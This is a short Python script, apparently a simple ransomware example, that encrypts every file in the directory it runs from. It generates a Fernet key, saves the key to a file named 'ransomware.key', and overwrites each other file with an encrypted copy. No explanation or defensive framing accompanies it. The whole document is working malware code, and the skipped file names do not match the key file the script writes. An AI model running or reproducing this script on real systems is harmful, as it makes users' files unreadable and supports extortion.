import os
from cryptography.fernet import Fernet

files = []
for file in os.listdir():
    if  file == "ransom.py"or file == "generatedkey.key" or file == "ransom.py":
        continue

    if os.path.isfile(file):
        files.append(file)

print(files)


key = Fernet.generate_key()

print(key)

with open("ransomware.key", "wb") as generatedkey:
    generatedkey.write(key)

for file in files:
    with open(file, "rb") as the_file:
        contents = the_file.read()

        contents_encrypted = Fernet(key).encrypt(contents)
        with open(file, "wb") as the_file:
            the_file.write(contents_encrypted)